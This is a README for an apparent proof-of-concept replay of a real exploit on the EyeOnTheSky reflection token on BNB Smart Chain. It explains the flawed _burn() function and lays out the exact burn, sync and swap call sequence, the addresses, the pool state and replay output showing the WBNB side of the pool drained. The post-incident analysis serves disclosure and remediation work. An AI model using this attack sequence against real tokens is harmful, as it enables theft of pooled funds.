# EyeOnTheSky-69k-PoC

>**Chain:** BNB Smart Chain
>
>**Root Cause:** reflection-token `_burn()` compares and subtracts a token-denominated amount against the account's reflection balance (`_rOwned`, ~1.36e53× larger) and decrements `_tTotal` without touching `_rTotal` — any dust holder can collapse total supply and move `balanceOf(pair)` at will

<img width="1226" height="383" alt="image" src="https://github.com/user-attachments/assets/f5e4c694-9385-4b2d-b744-c0c366074b68" />

---

## Summary

EyeOnTheSky (EOS, `0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E`) is a SafeMoon-style
reflection token: balances are stored as reflection shares (`_rOwned`) and converted to token
amounts by `_getRate()`. The EOS/WBNB PancakeSwap V2 pair
`0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36` held 681,556.43 EOS and 124.702548070145220572
WBNB before the attack.

In one transaction the attacker collapsed EOS `totalSupply` from 700,000 to 7,150.319 EOS with a
`burn(692,849,680,681,943,412,647,198)` call made from an account holding 0.066 EOS, called
`pair.sync()` while `balanceOf(pair)` was **1**, then called `burn(3)` to trigger the
`_getCurrentSupply()` fallback and rebound `balanceOf(pair)` to 6,821,335,301,070,826,993,102.
`pair.swap()` counted that phantom balance minus the reserve of 1 as a real EOS input and paid
out the pool's entire WBNB side.

- **Attack block:** 136,510,891 (BSC), transaction index 15
- **Fork block used by this PoC:** 136,510,889 (= attack block − 2; identical to the attack's parent block 136,510,890 for every account involved)
- **Tx hash:** `0xd5a678978cfece2a1a6d31696d2e92af4be6a0e57e29f12000d138296a8679fd`
- **Attacker EOA:** `0x0afCc6720f438907Ca3bEfc24df9036984AE7311`
- **Loss:** 124.702548070145220571 WBNB (≈ $68.6k at $550/BNB) paid out as native BNB
- **Net attacker gain after gas:** 124.702391345645220571 BNB
- **Capital required:** gas only — no flash loan, no borrowed tokens
- **Historical gas:** 1,567,245 × 0.1 gwei = 0.0001567245 BNB

## Root cause

`Token._burn()` (`Token.sol:658`, verified source in `evidence/Token_verified.sol`) mixes two units that
the reflection accounting keeps separate:

```solidity
function _burn(address _who, uint256 _value) internal {
    require(_value <= _rOwned[_who]);          // _value is a TOKEN amount (wei)
    _rOwned[_who] = _rOwned[_who].sub(_value); // ...subtracted from a REFLECTION share balance
    _tTotal = _tTotal.sub(_value);             // ...while _rTotal is never reduced
    emit Transfer(_who, address(0), _value);
}
```

<img width="885" height="244" alt="image" src="https://github.com/user-attachments/assets/6db13b2f-2f81-422d-b40f-37f12ea5ff62" />


- `_rOwned` is scaled by `_getRate()` (~1.358e53 at the fork block), so the `require` accepts
  token amounts up to the account's *share* balance — ~1.36e53 times more than the account
  actually owns. A holder of 0.066 EOS can burn trillions of EOS.
- Reducing `_tTotal` while `_rTotal` stays constant inflates `rate = rSupply / tSupply`, which
  deflates `balanceOf()` for every non-excluded account — including the AMM pair.
- `pair.sync()` is permissionless and trusts `balanceOf(pair)`, so the manipulated value becomes
  the pair's reserve. A second burn overflows the excluded balance out of `_getCurrentSupply()`'s
  inputs, the guard returns `(_rTotal, _tTotal)`, and `balanceOf(pair)` rebounds 100× lower than
  its true 681,556 EOS.

<img width="1184" height="262" alt="image" src="https://github.com/user-attachments/assets/2bbe30c5-935f-426f-98a7-64760a05e5d6" />


The correct burn must move reflection units (`rValue = _value × rate`), update both `_rOwned`
and `_rTotal`, and validate against `balanceOf(_who)` — see the remediation section of
[WRITEUP.md](./WRITEUP.md).

Exploit TX: [View transaction on Phalcon](https://app.blocksec.com/phalcon/explorer/tx/bsc/0xd5a678978cfece2a1a6d31696d2e92af4be6a0e57e29f12000d138296a8679fd)

## Crafted calldata

The transaction is a contract creation with 5,746 bytes of input: 5,714 bytes of creation code
plus one 32-byte constructor argument — the payout address `0x0afCc…`. The creation code
deploys a 4,926-byte child executor and calls `run()` in the same transaction.

| Step | Call | Value / effect |
|---|---|---|
| 1 | `CREATE` from `0x0afCc…` (nonce 0) | attack contract `0x3D2F7ab391860277F4d74FE8C9f7AdA68701042b` |
| 2 | constructor `CREATE` | child executor `0xA69f137aa810F1872C1a5BcD0B0CaC8560fdD371`, then `run()` |
| 3 | `0xC716….bead4df7([EOS.burn(692849680681943412647198)])` | `_tTotal` 7.00e23 → 7,150,319,318,056,587,352,802; `balanceOf(pair)` → 1 |
| 4 | `pair.sync()` | reserves `(1 EOS, 124,702,548,070,145,220,572 WBNB)` |
| 5 | `0xC716….bead4df7([EOS.burn(3)])` | `_tTotal` → 7,150,319,318,056,587,352,799; excluded `_tOwned` now exceeds `tSupply`; `_getCurrentSupply()` falls back to `(_rTotal, _tTotal)`; `balanceOf(pair)` → 6,821,335,301,070,826,993,102 |
| 6 | `pair.swap(0, 124702548070145220571, child, "")` | `amount0In = 6,821,335,301,070,826,993,101` is phantom (no EOS moved); WBNB paid to the child |
| 7 | `WBNB.withdraw(124702548070145220571)` | BNB sent to the child, forwarded to `0x0afCc…` |
| 8 | `child.destroy()` | `SELFDESTRUCT`, no code left behind |

The batch entrypoint on the helper is `bead4df7(bytes,bytes)`: at the fork block `0xC716…` is an
EOA carrying an EIP-7702 delegation designator (`0xef0100 || 0x360033ba9ce13bfdef3b007bc346433d56e22d2e`)
whose delegate executes the `burn` calls.

### Addresses

| Role | Address |
|---|---|
| Attacker EOA | `0x0afCc6720f438907Ca3bEfc24df9036984AE7311` |
| Attack contract (tx `to`) | `0x3D2F7ab391860277F4d74FE8C9f7AdA68701042b` |
| Child executor | `0xA69f137aa810F1872C1a5BcD0B0CaC8560fdD371` |
| Burn helper (EIP-7702 EOA) | `0xC716052513EE76914F63d1cB983C881b6f6090a7` |
| Helper delegate | `0x360033ba9ce13bfdef3b007bc346433d56e22d2e` |
| EOS token | `0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E` |
| PancakeSwap V2 pair (EOS/WBNB) | `0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36` |
| WBNB | `0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c` |
| Excluded EOS account | `0x44691b3FfA835C9bDc5C904383fa83DaA824E996` |

### Pair state at fork block 136,510,889

```text
EOS totalSupply                    700000000000000000000000
_rTotal                          97052930139663314794969851527710815928159928936148161262299343080014953834074
excluded[1] _tOwned                 7150319318056587352800
excluded[1] _rOwned                 2931219161526958435163158155744822273671419163695886323943876456787971638770
rSupply                            94121710978136356359806693371965993654488509772452274938355466623226982195304
tSupply                             692849680681943412647200
rate                                135847231517082077169139310485559163157543719403432974
pair balanceOf(EOS)                 681556431511614227095644
pair getReserves()                  (681556431511614227095644, 124702548070145220572)
pair WBNB balance                   124702548070145220572
helper EOS dust                     66462928506961545
attacker EOA BNB                     98400580700000000 (gas money) / nonce 0
```

**Output:**

```text
=== STATE (fork block 136510889 = attack block 136510891 - 2)
                                                  BEFORE                           AFTER
EOS totalSupply                 700000000000000000000000          7150319318056587352799
pair reserve0 (EOS)             681556431511614227095644          6821335301070826993102
pair reserve1 (WBNB)               124702548070145220572                               1
pair EOS balanceOf              681556431511614227095644          6821335301070826993102
pair WBNB balanceOf                124702548070145220572                               1
attacker EOA BNB (wei)                 98400580700000000           124800948650845220571
attacker EOA WBNB                                      0                               0
helper EOS (dust)                      66462928506961545                 665192050835129

tx            <hash>  status success  type 0  gasUsed 1569745  logs 13
contract      <address> (self-destructed, code empty)
payout        loot credited to 0x0afCc6720f438907Ca3bEfc24df9036984AE7311

=== ATTACKER ECONOMICS
loot received                 124702548070145220571 wei  124.702548070145220571 BNB
gas paid (historical)               156724500000000 wei  0.000156724500000000 BNB
NET GAIN                      124702391345645220571 wei  124.702391345645220571 BNB
attacker final balance        124800791926345220571 wei  124.800791926345220571 BNB
```

<img width="1192" height="416" alt="image" src="https://github.com/user-attachments/assets/2a5c3cb0-a0be-47a2-9f34-50caad7f07d9" />

The replay executes 1,569,745 gas vs 1,567,245 historically: the payout EOA is cold in the
replay while on-chain it was `tx.origin` (warm), a fixed +2,500. All call frames and all 13 logs
are identical; the net gain uses the historical gas. The full reasoning, arithmetic and
gas-fidelity proof are in [WRITEUP.md](./WRITEUP.md).

Historical trace: [attack_trace.coffee](./attack_trace.coffee).

---

>
>Company : https://blockraider.io/
>
>Community : https://discord.gg/Vqqt7jyRr7
>
>Disclosure : https://t.me/blockraider_alerts_bot

<img width="161" height="51" alt="blockraider" src="https://github.com/user-attachments/assets/dc86222a-b5fb-49e8-9a9d-350973b7521d" />
